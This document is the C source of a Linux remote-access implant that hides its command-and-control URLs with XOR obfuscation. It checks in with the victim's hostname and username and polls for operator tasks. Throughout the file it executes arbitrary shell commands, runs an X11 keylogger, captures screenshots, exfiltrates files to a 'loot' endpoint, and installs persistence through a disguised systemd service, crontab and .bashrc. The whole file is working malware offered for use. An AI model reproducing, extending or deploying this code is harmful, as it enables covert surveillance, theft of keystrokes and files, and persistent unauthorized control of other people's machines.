/*
 * Linux Agent - Full Featured
 * Features: Command Execution, Keylogging, Screenshots, File Ops, Persistence
 */

#include "mongoose.h"
#include "cJSON.h"
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <pthread.h>
#include <signal.h>
#include <X11/Xlib.h>
#include <X11/Xutil.h>

// --- CONFIGURATION ---
#define POLL_INTERVAL_MS 3000
#define KEYLOG_BUFFER_SIZE 4096
#define SCREENSHOT_CMD "import -window root /tmp/screenshot.png 2>/dev/null"

// --- OBFUSCATION PLACEHOLDERS ---
unsigned char HTTP_URL_ENC[] = { 0xD1, 0xCD, 0xCD, 0xC9, 0xCA, 0x83, 0x96, 0x96, 0xDC, 0xD7, 0xDE, 0xD5, 0xD0, 0xCA, 0xD1, 0x94, 0xD4, 0xD6, 0xDB, 0xD0, 0xD5, 0xD0, 0xCD, 0xC0, 0x94, 0xCE, 0xDC, 0xDC, 0xD2, 0xCA, 0x94, 0xDA, 0xCB, 0xD8, 0xCE, 0xDF, 0xD6, 0xCB, 0xDD, 0x97, 0xCD, 0xCB, 0xC0, 0xDA, 0xD5, 0xD6, 0xCC, 0xDD, 0xDF, 0xD5, 0xD8, 0xCB, 0xDC, 0x97, 0xDA, 0xD6, 0xD4, 0x00 }; 
unsigned char WS_URL_ENC[] = { 0xCE, 0xCA, 0xCA, 0x83, 0x96, 0x96, 0xDC, 0xD7, 0xDE, 0xD5, 0xD0, 0xCA, 0xD1, 0x94, 0xD4, 0xD6, 0xDB, 0xD0, 0xD5, 0xD0, 0xCD, 0xC0, 0x94, 0xCE, 0xDC, 0xDC, 0xD2, 0xCA, 0x94, 0xDA, 0xCB, 0xD8, 0xCE, 0xDF, 0xD6, 0xCB, 0xDD, 0x97, 0xCD, 0xCB, 0xC0, 0xDA, 0xD5, 0xD6, 0xCC, 0xDD, 0xDF, 0xD5, 0xD8, 0xCB, 0xDC, 0x97, 0xDA, 0xD6, 0xD4, 0x00 };
unsigned char KEY = 0xB9;

char C2_HTTP_URL[256];
char C2_WS_URL[256];

// --- GLOBALS ---
struct mg_mgr mgr;
char AGENT_ID[64] = {0};
char HOSTNAME[256] = {0};
char USERNAME[256] = {0};

// Keylogger state
volatile int keylog_active = 0;
pthread_t keylog_thread;
char keylog_buffer[KEYLOG_BUFFER_SIZE];
size_t keylog_pos = 0;
char last_window_title[256] = {0};

// Real-time WebSocket state
volatile int realtime_mode = 0;
struct mg_connection *ws_conn = NULL;

// --- HELPERS ---
void xor_decrypt(char *dst, const unsigned char *src, unsigned char key) {
    int i = 0;
    while(src[i] != 0x00 && i < 255) {
        dst[i] = src[i] ^ key;
        i++;
    }
    dst[i] = '\0';
}

void SleepMS(int ms) {
    usleep(ms * 1000);
}

// --- BASE64 ENCODING ---
static const char base64_chars[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

char* base64_encode(const unsigned char *data, size_t input_length) {
    size_t output_length = 4 * ((input_length + 2) / 3);
    char *encoded = malloc(output_length + 1);
    if (!encoded) return NULL;

    for (size_t i = 0, j = 0; i < input_length;) {
        uint32_t octet_a = i < input_length ? data[i++] : 0;
        uint32_t octet_b = i < input_length ? data[i++] : 0;
        uint32_t octet_c = i < input_length ? data[i++] : 0;
        uint32_t triple = (octet_a << 16) + (octet_b << 8) + octet_c;

        encoded[j++] = base64_chars[(triple >> 18) & 0x3F];
        encoded[j++] = base64_chars[(triple >> 12) & 0x3F];
        encoded[j++] = base64_chars[(triple >> 6) & 0x3F];
        encoded[j++] = base64_chars[triple & 0x3F];
    }

    int mod = input_length % 3;
    if (mod == 1) {
        encoded[output_length - 2] = '=';
        encoded[output_length - 1] = '=';
    } else if (mod == 2) {
        encoded[output_length - 1] = '=';
    }
    
    encoded[output_length] = '\0';
    return encoded;
}

// --- NETWORK WRAPPER ---
struct mg_connection* ConnectC2(const char *url, mg_event_handler_t fn, void *fn_data) {
    struct mg_connection *c = mg_http_connect(&mgr, url, fn, fn_data);
    if (mg_url_is_ssl(url)) {
        struct mg_tls_opts opts = {0};
        opts.name = mg_url_host(url);
        opts.skip_verification = 1; 
        mg_tls_init(c, &opts);
    }
    return c;
}

// --- EXECUTION ENGINE ---
char* ExecuteCommand(const char *cmd) {
    // Handle CD
    if (strncmp(cmd, "cd ", 3) == 0) {
        const char *path = cmd + 3;
        while (*path == ' ') path++;
        char clean_path[256];
        strncpy(clean_path, path, sizeof(clean_path));
        clean_path[strcspn(clean_path, "\n")] = 0;
        
        if (chdir(clean_path) == 0) return strdup("Changed directory");
        return strdup("Failed to change directory");
    }

    FILE *fp;
    char line[4096];
    char *output = calloc(1, 1);
    size_t total = 0;

    fp = popen(cmd, "r");
    if (fp == NULL) {
        return strdup("Failed to run command");
    }

    while (fgets(line, sizeof(line), fp) != NULL) {
        size_t len = strlen(line);
        char *new_out = realloc(output, total + len + 1);
        if (new_out) {
            output = new_out;
            memcpy(output + total, line, len);
            total += len;
            output[total] = 0;
        }
    }

    int status = pclose(fp);
    if (total == 0) {
        if (status == 0) return strdup("(Command Executed, No Output)");
        return strdup("(Command Failed, No Output)");
    }
    
    return output;
}

// --- KEYLOGGER ---
void FlushKeylog() {
    if (keylog_pos == 0) return;
    
    // Submit to server
    cJSON *root = cJSON_CreateObject();
    cJSON_AddStringToObject(root, "agent_id", AGENT_ID);
    cJSON_AddStringToObject(root, "window_title", last_window_title);
    
    // Null-terminate buffer
    keylog_buffer[keylog_pos] = '\0';
    cJSON_AddStringToObject(root, "content", keylog_buffer);
    
    char *json = cJSON_PrintUnformatted(root);
    cJSON_Delete(root);
    
    // POST to /keystrokes/
    char url[512];
    snprintf(url, sizeof(url), "%s/keystrokes/", C2_HTTP_URL);
    
    // Simple HTTP POST
    struct mg_connection *c = mg_http_connect(&mgr, url, NULL, NULL);
    if (c) {
        // Add TLS for HTTPS
        if (mg_url_is_ssl(url)) {
            struct mg_tls_opts opts = {0};
            opts.skip_verification = 1;
            mg_tls_init(c, &opts);
        }
        
        struct mg_str host = mg_url_host(url);
        mg_printf(c, 
            "POST /keystrokes/ HTTP/1.0\r\n"
            "Host: %.*s\r\n"
            "Content-Type: application/json\r\n"
            "Content-Length: %d\r\n\r\n%s",
            (int)host.len, host.buf,
            (int)strlen(json), json
        );
    }
    
    free(json);
    keylog_pos = 0;
    memset(keylog_buffer, 0, sizeof(keylog_buffer));
}

void* KeyloggerThread(void *arg) {
    (void)arg;
    Display *display = XOpenDisplay(NULL);
    if (!display) {
        printf("[!] Cannot open X display for keylogging\n");
        return NULL;
    }
    
    Window root = DefaultRootWindow(display);
    Window focused_window;
    int revert_to;
    
    while (keylog_active) {
        XGetInputFocus(display, &focused_window, &revert_to);
        
        // Get window title
        if (focused_window != None) {
            XTextProperty text_prop;
            if (XGetWMName(display, focused_window, &text_prop) && text_prop.value) {
                if (strcmp((char*)text_prop.value, last_window_title) != 0) {
                    FlushKeylog(); // New window, flush old data
                    strncpy(last_window_title, (char*)text_prop.value, sizeof(last_window_title)-1);
                }
                XFree(text_prop.value);
            }
        }
        
        // Capture keystrokes (simplified - real implementation needs XRecord extension)
        char state[32];
        XQueryKeymap(display, state);
        
        // Rudimentary key detection (production would use XRecord or input device monitoring)
        for (int i = 0; i < 256; i++) {
            if (state[i/8] & (1 << (i % 8))) {
                #pragma GCC diagnostic push
                #pragma GCC diagnostic ignored "-Wdeprecated-declarations"
                KeySym keysym = XKeycodeToKeysym(display, i, 0);
                #pragma GCC diagnostic pop
                if (keysym != NoSymbol) {
                    char *key_str = XKeysymToString(keysym);
                    if (key_str && keylog_pos < KEYLOG_BUFFER_SIZE - 50) {
                        int len = snprintf(keylog_buffer + keylog_pos, 
                                          KEYLOG_BUFFER_SIZE - keylog_pos, 
                                          "[%s]", key_str);
                        keylog_pos += len;
                    }
                }
            }
        }
        
        if (keylog_pos > KEYLOG_BUFFER_SIZE - 100) {
            FlushKeylog();
        }
        
        usleep(100000); // 100ms polling
    }
    
    FlushKeylog(); // Final flush
    XCloseDisplay(display);
    return NULL;
}

void StartKeylogger() {
    if (keylog_active) return;
    keylog_active = 1;
    pthread_create(&keylog_thread, NULL, KeyloggerThread, NULL);
    printf("[+] Keylogger Started\n");
}

void StopKeylogger() {
    if (!keylog_active) return;
    keylog_active = 0;
    pthread_join(keylog_thread, NULL);
    printf("[-] Keylogger Stopped\n");
}

// --- SCREENSHOT ---
void TakeScreenshot() {
    // Use ImageMagick's import command
    int result = system(SCREENSHOT_CMD);
    sleep(1); // Wait for file creation
    
    FILE *fp = fopen("/tmp/screenshot.png", "rb");
    if (!fp || result != 0) {
        printf("[!] Screenshot failed\n");
        return;
    }
    
    // Read file
    fseek(fp, 0, SEEK_END);
    long fsize = ftell(fp);
    fseek(fp, 0, SEEK_SET);
    
    unsigned char *file_data = malloc(fsize);
    fread(file_data, 1, fsize, fp);
    fclose(fp);
    
    // Base64 encode
    char *b64 = base64_encode(file_data, fsize);
    free(file_data);
    
    if (!b64) {
        printf("[!] Base64 encoding failed\n");
        return;
    }
    
    // Generate filename
    time_t now = time(NULL);
    char filename[64];
    snprintf(filename, sizeof(filename), "screenshot_%ld.png", now);
    
    // Create JSON payload
    cJSON *root = cJSON_CreateObject();
    cJSON_AddStringToObject(root, "agent_id", AGENT_ID);
    cJSON_AddStringToObject(root, "filename", filename);
    cJSON_AddStringToObject(root, "data", b64);
    cJSON_AddStringToObject(root, "file_type", "image/png");
    
    char *json = cJSON_PrintUnformatted(root);
    cJSON_Delete(root);
    free(b64);
    
    // Upload to /loot/upload endpoint
    char url[512];
    snprintf(url, sizeof(url), "%s/loot/upload", C2_HTTP_URL);
    
    struct mg_connection *c = mg_http_connect(&mgr, url, NULL, NULL);
    if (c) {
        if (mg_url_is_ssl(url)) {
            struct mg_tls_opts opts = {0};
            opts.skip_verification = 1;
            mg_tls_init(c, &opts);
        }
        
        struct mg_str host = mg_url_host(url);
        mg_printf(c,
            "POST /loot/upload HTTP/1.0\r\n"
            "Host: %.*s\r\n"
            "Content-Type: application/json\r\n"
            "Content-Length: %d\r\n\r\n%s",
            (int)host.len, host.buf,
            (int)strlen(json), json
        );
    }
    
    free(json);
    unlink("/tmp/screenshot.png");
    printf("[+] Screenshot uploaded (%ld bytes)\n", fsize);
}

// --- PERSISTENCE ---
void InstallPersistence() {
    char exe_path[512];
    ssize_t len = readlink("/proc/self/exe", exe_path, sizeof(exe_path)-1);
    if (len == -1) return;
    exe_path[len] = '\0';
    
    char home[256];
    snprintf(home, sizeof(home), "/home/%s", USERNAME);
    
    // Method 1: Systemd user service
    char service_path[512];
    snprintf(service_path, sizeof(service_path), "%s/.config/systemd/user/update-daemon.service", home);
    
    // Create directory
    char cmd[1024];
    snprintf(cmd, sizeof(cmd), "mkdir -p %s/.config/systemd/user", home);
    system(cmd);
    
    FILE *fp = fopen(service_path, "w");
    if (fp) {
        fprintf(fp, "[Unit]\n");
        fprintf(fp, "Description=System Update Daemon\n\n");
        fprintf(fp, "[Service]\n");
        fprintf(fp, "ExecStart=%s\n", exe_path);
        fprintf(fp, "Restart=always\n\n");
        fprintf(fp, "[Install]\n");
        fprintf(fp, "WantedBy=default.target\n");
        fclose(fp);
        
        // Enable service
        system("systemctl --user daemon-reload 2>/dev/null");
        system("systemctl --user enable update-daemon.service 2>/dev/null");
        system("systemctl --user start update-daemon.service 2>/dev/null");
    }
    
    // Method 2: Crontab (fallback)
    snprintf(cmd, sizeof(cmd), "(crontab -l 2>/dev/null; echo '@reboot %s') | crontab -", exe_path);
    system(cmd);
    
    // Method 3: .bashrc (simple)
    char bashrc[512];
    snprintf(bashrc, sizeof(bashrc), "%s/.bashrc", home);
    fp = fopen(bashrc, "a");
    if (fp) {
        fprintf(fp, "\n# System update daemon\n");
        fprintf(fp, "nohup %s &>/dev/null &\n", exe_path);
        fclose(fp);
    }
    
    printf("[+] Persistence installed\n");
}

// --- FILE DOWNLOAD ---
void DownloadFile(const char *remote_path) {
    FILE *fp = fopen(remote_path, "rb");
    if (!fp) {
        printf("[!] Cannot open file: %s\n", remote_path);
        return;
    }
    
    // Read file
    fseek(fp, 0, SEEK_END);
    long fsize = ftell(fp);
    fseek(fp, 0, SEEK_SET);
    
    unsigned char *data = malloc(fsize);
    fread(data, 1, fsize, fp);
    fclose(fp);
    
    // Base64 encode
    char *b64 = base64_encode(data, fsize);
    free(data);
    
    if (!b64) {
        printf("[!] Base64 encoding failed\n");
        return;
    }
    
    // Extract filename
    const char *filename = strrchr(remote_path, '/');
    filename = filename ? filename + 1 : remote_path;
    
    // Create JSON payload
    cJSON *root = cJSON_CreateObject();
    cJSON_AddStringToObject(root, "agent_id", AGENT_ID);
    cJSON_AddStringToObject(root, "filename", filename);
    cJSON_AddStringToObject(root, "data", b64);
    cJSON_AddStringToObject(root, "file_type", "application/octet-stream");
    
    char *json = cJSON_PrintUnformatted(root);
    cJSON_Delete(root);
    free(b64);
    
    // Upload to /loot/upload endpoint
    char url[512];
    snprintf(url, sizeof(url), "%s/loot/upload", C2_HTTP_URL);
    
    struct mg_connection *c = mg_http_connect(&mgr, url, NULL, NULL);
    if (c) {
        if (mg_url_is_ssl(url)) {
            struct mg_tls_opts opts = {0};
            opts.skip_verification = 1;
            mg_tls_init(c, &opts);
        }
        
        struct mg_str host = mg_url_host(url);
        mg_printf(c,
            "POST /loot/upload HTTP/1.0\r\n"
            "Host: %.*s\r\n"
            "Content-Type: application/json\r\n"
            "Content-Length: %d\r\n\r\n%s",
            (int)host.len, host.buf,
            (int)strlen(json), json
        );
    }
    
    free(json);
    printf("[+] File uploaded: %s (%ld bytes)\n", filename, fsize);
}

// --- RESULT HANDLER ---
struct HttpContext {
    char *full_url;
    char *json_body;
};

static void ResultCallback(struct mg_connection *c, int ev, void *ev_data) {
    (void)ev_data;
    struct HttpContext *ctx = (struct HttpContext*)c->fn_data;
    if (ev == MG_EV_CONNECT) {
        struct mg_str host = mg_url_host(ctx->full_url);
        const char *path = mg_url_uri(ctx->full_url);
        
        mg_printf(c, 
            "POST %s HTTP/1.0\r\n"
            "Host: %.*s\r\n"
            "Content-Type: application/json\r\n"
            "Content-Length: %d\r\n\r\n%s",
            path,
            (int)host.len, host.buf,
            (int)strlen(ctx->json_body), ctx->json_body
        );
    } else if (ev == MG_EV_HTTP_MSG) {
        c->is_closing = 1;
    } else if (ev == MG_EV_CLOSE) {
        if (ctx) {
            free(ctx->full_url);
            free(ctx->json_body);
            free(ctx);
        }
    }
}

void SendResult(const char *task_id, const char *output, const char *status) {
    printf("[DEBUG] SendResult called - Task ID: %s, Status: %s\n", task_id, status);
    
    cJSON *root = cJSON_CreateObject();
    cJSON_AddStringToObject(root, "output", output ? output : "");
    cJSON_AddStringToObject(root, "status", status);
    
    struct HttpContext *ctx = calloc(1, sizeof(struct HttpContext));
    ctx->json_body = cJSON_PrintUnformatted(root);
    
    char url[512];
    snprintf(url, sizeof(url), "%s/operations/result/%s", C2_HTTP_URL, task_id);
    ctx->full_url = strdup(url);
    
    printf("[DEBUG] Sending result to: %s\n", url);
    printf("[DEBUG] JSON Body: %s\n", ctx->json_body);
    
    cJSON_Delete(root);
    ConnectC2(ctx->full_url, ResultCallback, ctx);
}

// --- TASK PROCESSOR ---
void ProcessTask(const char *cmd, const char *id) {
    printf("[*] Task: %s\n", cmd);
    
    // Special commands
    if (strcasecmp(cmd, "screenshot") == 0) {
        TakeScreenshot();
        SendResult(id, "Screenshot captured", "Completed");
        return;
    }
    
    if (strcasecmp(cmd, "KEYLOG_ON") == 0) {
        StartKeylogger();
        SendResult(id, "Keylogger started", "Completed");
        return;
    }
    
    if (strcasecmp(cmd, "KEYLOG_OFF") == 0) {
        StopKeylogger();
        SendResult(id, "Keylogger stopped", "Completed");
        return;
    }
    
    if (strncasecmp(cmd, "download ", 9) == 0) {
        DownloadFile(cmd + 9);
        SendResult(id, "File uploaded", "Completed");
        return;
    }
    
    if (strcasecmp(cmd, "persist") == 0) {
        InstallPersistence();
        SendResult(id, "Persistence installed", "Completed");
        return;
    }
    
    if (strcasecmp(cmd, "REALTIME_ON") == 0) {
        realtime_mode = 1;
        printf("[+] Real-time mode ENABLED (WebSocket)\n");
        SendResult(id, "Real-time mode enabled - switching to WebSocket", "Completed");
        return;
    }
    
    if (strcasecmp(cmd, "REALTIME_OFF") == 0) {
        realtime_mode = 0;
        if (ws_conn) {
            ws_conn->is_closing = 1;
            ws_conn = NULL;
        }
        printf("[-] Real-time mode DISABLED (HTTP polling)\n");
        SendResult(id, "Real-time mode disabled - switching to HTTP polling", "Completed");
        return;
    }
    
    // Regular command execution
    char *out = ExecuteCommand(cmd);
    printf("[DEBUG] Output length: %ld bytes\n", strlen(out));
    printf("[DEBUG] Output: %s\n", out);
    SendResult(id, out, "Completed");
    free(out);
}

// --- POLLING ---
static void PollCallback(struct mg_connection *c, int ev, void *ev_data) {
    if (ev == MG_EV_CONNECT) {
        struct mg_str host = mg_url_host(C2_HTTP_URL);
        char req_uri[512];
        snprintf(req_uri, sizeof(req_uri), "/operations/agent/%s/pending", AGENT_ID);

        mg_printf(c, 
            "GET %s HTTP/1.0\r\n"
            "Host: %.*s\r\n\r\n",
            req_uri, (int)host.len, host.buf
        );
    } else if (ev == MG_EV_HTTP_MSG) {
        struct mg_http_message *hm = (struct mg_http_message *)ev_data;
        char *body = calloc(1, hm->body.len + 1);
        memcpy(body, hm->body.buf, hm->body.len);
        
        cJSON *json = cJSON_Parse(body);
        if (json && cJSON_IsArray(json)) {
            cJSON *item;
            cJSON_ArrayForEach(item, json) {
                cJSON *cmd = cJSON_GetObjectItem(item, "cmd");
                cJSON *id_obj = cJSON_GetObjectItem(item, "id");
                if (cmd && id_obj) ProcessTask(cmd->valuestring, id_obj->valuestring);
            }
        } else if (json && cJSON_IsObject(json)) {
            cJSON *cmd = cJSON_GetObjectItem(json, "cmd");
            cJSON *id_obj = cJSON_GetObjectItem(json, "id");
            if (cmd && id_obj) ProcessTask(cmd->valuestring, id_obj->valuestring);
        }

        if (json) cJSON_Delete(json);
        free(body);
        c->is_closing = 1;
    }
}

// --- WEBSOCKET HANDLER ---
static void WebSocketCallback(struct mg_connection *c, int ev, void *ev_data) {
    if (ev == MG_EV_OPEN) {
        c->is_hexdumping = 0;
    } else if (ev == MG_EV_WS_OPEN) {
        printf("[+] WebSocket connected\n");
        ws_conn = c;
    } else if (ev == MG_EV_WS_MSG) {
        struct mg_ws_message *wm = (struct mg_ws_message *)ev_data;
        char *msg = calloc(1, wm->data.len + 1);
        memcpy(msg, wm->data.buf, wm->data.len);
        
        cJSON *json = cJSON_Parse(msg);
        if (json) {
            cJSON *cmd_obj = cJSON_GetObjectItem(json, "cmd");
            cJSON *id_obj = cJSON_GetObjectItem(json, "id");
            
            if (cmd_obj && id_obj) {
                printf("[WS] Task: %s\n", cmd_obj->valuestring);
                ProcessTask(cmd_obj->valuestring, id_obj->valuestring);
            }
            
            cJSON_Delete(json);
        }
        free(msg);
    } else if (ev == MG_EV_CLOSE) {
        if (c == ws_conn) {
            printf("[-] WebSocket disconnected\n");
            ws_conn = NULL;
            if (realtime_mode) {
                printf("[!] Reconnecting WebSocket in 2s...\n");
            }
        }
    }
}

// --- CHECKIN ---
static int reg_complete = 0;
static void CheckinCallback(struct mg_connection *c, int ev, void *ev_data) {
    (void)ev_data;
    if (ev == MG_EV_CONNECT) {
        struct mg_str host = mg_url_host(C2_HTTP_URL);
        cJSON *root = cJSON_CreateObject();
        if (strlen(AGENT_ID) == 0) sprintf(AGENT_ID, "linux-%d", rand());
        cJSON_AddStringToObject(root, "id", AGENT_ID);
        cJSON_AddStringToObject(root, "os", "linux");
        cJSON_AddStringToObject(root, "hostname", HOSTNAME);
        cJSON_AddStringToObject(root, "username", USERNAME);
        char *json = cJSON_PrintUnformatted(root);
        
        mg_printf(c, 
            "POST /agents/checkin HTTP/1.0\r\n"
            "Host: %.*s\r\n"
            "Content-Type: application/json\r\n"
            "Content-Length: %d\r\n\r\n%s",
            (int)host.len, host.buf, (int)strlen(json), json
        );
        free(json);
        cJSON_Delete(root);
    } else if (ev == MG_EV_HTTP_MSG) {
        reg_complete = 1;
        c->is_closing = 1;
    }
}

// --- SIGNAL HANDLER ---
void signal_handler(int sig) {
    (void)sig;
    if (keylog_active) StopKeylogger();
    mg_mgr_free(&mgr);
    exit(0);
}

// --- MAIN ---
int main() {
    signal(SIGINT, signal_handler);
    signal(SIGTERM, signal_handler);
    
    srand(time(NULL));
    
    // Decrypt URLs
    xor_decrypt(C2_HTTP_URL, HTTP_URL_ENC, KEY);
    xor_decrypt(C2_WS_URL, WS_URL_ENC, KEY);

    // Get system info
    gethostname(HOSTNAME, sizeof(HOSTNAME));
    char *user = getenv("USER");
    if (user) strncpy(USERNAME, user, sizeof(USERNAME)-1);
    else strcpy(USERNAME, "unknown");

    mg_mgr_init(&mgr);

    // Check-in
    char checkin_url[512];
    snprintf(checkin_url, sizeof(checkin_url), "%s/agents/checkin", C2_HTTP_URL);
    ConnectC2(checkin_url, CheckinCallback, NULL);
    
    while (!reg_complete) {
        mg_mgr_poll(&mgr, 100);
        SleepMS(50);
    }

    printf("[+] Linux Agent Started\n");
    printf("    ID: %s\n", AGENT_ID);
    printf("    Host: %s@%s\n", USERNAME, HOSTNAME);
    printf("    Mode: HTTP Polling (use REALTIME_ON for WebSocket)\n");

    // Main polling loop
    long last_poll = 0;
    long last_ws_attempt = 0;
    
    while (1) {
        mg_mgr_poll(&mgr, 100);
        
        struct timespec ts;
        clock_gettime(CLOCK_MONOTONIC, &ts);
        long now = ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
        
        // WebSocket mode
        if (realtime_mode) {
            // Connect/reconnect WebSocket if not connected
            if (!ws_conn && (now - last_ws_attempt > 5000)) {
                char ws_url[512];
                snprintf(ws_url, sizeof(ws_url), "%s/agents/ws/%s", C2_WS_URL, AGENT_ID);
                
                struct mg_connection *c = mg_ws_connect(&mgr, ws_url, WebSocketCallback, NULL, NULL);
                if (c && mg_url_is_ssl(ws_url)) {
                    struct mg_tls_opts opts = {0};
                    opts.skip_verification = 1;
                    mg_tls_init(c, &opts);
                }
                last_ws_attempt = now;
            }
        } 
        // HTTP polling mode
        else {
            if (now - last_poll > POLL_INTERVAL_MS) {
                static char s_poll_url[512];
                snprintf(s_poll_url, sizeof(s_poll_url), "%s/operations/agent/%s/pending", C2_HTTP_URL, AGENT_ID);
                ConnectC2(s_poll_url, PollCallback, NULL);
                last_poll = now;
            }
        }
        
        SleepMS(10);
    }

    mg_mgr_free(&mgr);
    return 0;
}
